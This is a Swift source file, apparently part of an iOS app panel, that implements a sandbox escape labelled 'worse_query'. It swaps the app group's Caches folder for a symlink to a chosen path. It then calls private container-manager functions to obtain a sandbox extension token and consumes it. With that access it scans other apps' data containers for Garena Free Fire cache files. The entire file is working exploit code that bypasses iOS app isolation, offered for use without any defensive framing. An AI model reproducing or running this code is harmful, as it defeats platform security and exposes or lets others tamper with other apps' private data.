import Foundation

final class WorseQueryBridge {
    static let shared = WorseQueryBridge()

    static let appGroupID = "group.com.takoxdino.panel"

    private var activeExtensions: [Int64] = []

    private init() {}

    // MARK: - Dynamic symbols from libsystem_containermanager.dylib

    private typealias QueryCreateFn = @convention(c) () -> UnsafeMutableRawPointer?
    private typealias QuerySetClassFn = @convention(c) (UnsafeMutableRawPointer, UInt64) -> Void
    private typealias QuerySetGroupFn = @convention(c) (UnsafeMutableRawPointer, xpc_object_t) -> Void
    private typealias QuerySetFlagsFn = @convention(c) (UnsafeMutableRawPointer, UInt64) -> Void
    private typealias QuerySetPartFn = @convention(c) (UnsafeMutableRawPointer, UInt64) -> Void
    private typealias QueryGetSingleResultFn = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutableRawPointer?
    private typealias QueryFreeFn = @convention(c) (UnsafeMutableRawPointer) -> Void
    private typealias CopySandboxTokenFn = @convention(c) (UnsafeMutableRawPointer) -> UnsafeMutablePointer<CChar>?
    private typealias ConsumeExtensionFn = @convention(c) (UnsafePointer<CChar>) -> Int64

    // MARK: - worse_query sandbox escape

    func unlockPath(_ targetPath: String, groupID: String = WorseQueryBridge.appGroupID) -> Bool {
        let fm = FileManager.default
        guard let groupRoot = fm.containerURL(forSecurityApplicationGroupIdentifier: groupID) else {
            return false
        }

        let cachesURL = groupRoot.appendingPathComponent("Library/Caches", isDirectory: true)
        let libraryURL = groupRoot.appendingPathComponent("Library", isDirectory: true)
        try? fm.createDirectory(at: libraryURL, withIntermediateDirectories: true)

        try? fm.removeItem(at: cachesURL)

        do {
            try fm.createSymbolicLink(atPath: cachesURL.path, withDestinationPath: targetPath)
        } catch {
            try? fm.createDirectory(at: cachesURL, withIntermediateDirectories: true)
            return false
        }

        defer {
            try? fm.removeItem(at: cachesURL)
            try? fm.createDirectory(at: cachesURL, withIntermediateDirectories: true)
        }

        guard let mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL) else {
            return false
        }
        defer { dlclose(mgr) }

        guard let queryCreate = dlsym(mgr, "container_query_create")?.assumingMemoryBound(to: QueryCreateFn.self).pointee,
              let querySetClass = dlsym(mgr, "container_query_set_class")?.assumingMemoryBound(to: QuerySetClassFn.self).pointee,
              let querySetGroup = dlsym(mgr, "container_query_set_group_identifiers")?.assumingMemoryBound(to: QuerySetGroupFn.self).pointee,
              let querySetFlags = dlsym(mgr, "container_query_operation_set_flags")?.assumingMemoryBound(to: QuerySetFlagsFn.self).pointee,
              let querySetPart = dlsym(mgr, "container_query_operation_set_part")?.assumingMemoryBound(to: QuerySetPartFn.self).pointee,
              let queryGetResult = dlsym(mgr, "container_query_get_single_result")?.assumingMemoryBound(to: QueryGetSingleResultFn.self).pointee,
              let queryFree = dlsym(mgr, "container_query_free")?.assumingMemoryBound(to: QueryFreeFn.self).pointee,
              let copyToken = dlsym(mgr, "container_copy_sandbox_token")?.assumingMemoryBound(to: CopySandboxTokenFn.self).pointee,
              let consumeExt = dlsym(UnsafeMutableRawPointer(bitPattern: -2), "sandbox_extension_consume")?.assumingMemoryBound(to: ConsumeExtensionFn.self).pointee
        else {
            return false
        }

        guard let query = queryCreate() else { return false }
        defer { queryFree(query) }

        querySetClass(query, 7)
        let identifier = xpc_string_create(groupID)
        defer { xpc_release(identifier) }
        querySetGroup(query, identifier)

        // iOS 27 flags (alt_flags = false in worse_query PoC)
        querySetFlags(query, 0x0000008000000000)

        // Part 3 = Library/Caches
        querySetPart(query, 3)

        guard let result = queryGetResult(query) else { return false }
        defer { container_free_object(result) }

        guard let token = copyToken(result) else { return false }
        defer { free(token) }

        let handle = consumeExt(token)
        if handle >= 0 {
            activeExtensions.append(handle)
            return true
        }
        return false
    }

    @_silgen_name("container_free_object")
    private func container_free_object(_ object: UnsafeMutableRawPointer)

    // MARK: - Locate Free Fire cache_res

    func findFreeFireCache(fileName: String) -> URL? {
        let fm = FileManager.default

        _ = unlockPath("/var/mobile/Containers/Data/Application")

        let root = URL(fileURLWithPath: "/var/mobile/Containers/Data/Application")
        if let apps = try? fm.contentsOfDirectory(at: root, includingPropertiesForKeys: nil) {
            for appDir in apps {
                let meta = appDir.appendingPathComponent(".com.apple.mobile_container_manager.metadata.plist")
                guard let metaData = try? Data(contentsOf: meta),
                      let plist = try? PropertyListSerialization.propertyList(from: metaData, format: nil) as? [String: Any],
                      let bundleID = plist["MCMMetadataIdentifier"] as? String else {
                    continue
                }

                let lower = bundleID.lowercased()
                guard lower.contains("freefire") || lower.contains("garena") || lower.contains("dts.freefire") else {
                    continue
                }

                let searchDirs = [
                    appDir.appendingPathComponent("Documents", isDirectory: true),
                    appDir.appendingPathComponent("Library/Caches", isDirectory: true),
                    appDir.appendingPathComponent("Library/Application Support", isDirectory: true)
                ]

                for dir in searchDirs {
                    if let found = searchCache(in: dir, fileName: fileName) {
                        _ = unlockPath(appDir.path)
                        return found
                    }
                }
            }
        }

        if let groupRoot = fm.containerURL(forSecurityApplicationGroupIdentifier: WorseQueryBridge.appGroupID) {
            for sub in ["Documents", "Library/Caches", ""] {
                let dir = sub.isEmpty ? groupRoot : groupRoot.appendingPathComponent(sub, isDirectory: true)
                if let found = searchCache(in: dir, fileName: fileName) {
                    return found
                }
            }
        }

        return nil
    }

    private func searchCache(in dir: URL, fileName: String) -> URL? {
        let fm = FileManager.default
        guard let items = try? fm.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil) else {
            return nil
        }

        let exact = dir.appendingPathComponent(fileName)
        if fm.fileExists(atPath: exact.path) {
            return exact
        }

        for item in items {
            if item.lastPathComponent.hasPrefix("cache_res") {
                return item
            }
        }

        for item in items {
            var isDir: ObjCBool = false
            if fm.fileExists(atPath: item.path, isDirectory: &isDir), isDir.boolValue {
                if let deeper = try? fm.contentsOfDirectory(at: item, includingPropertiesForKeys: nil) {
                    for sub in deeper where sub.lastPathComponent.hasPrefix("cache_res") {
                        return sub
                    }
                }
            }
        }
        return nil
    }
}
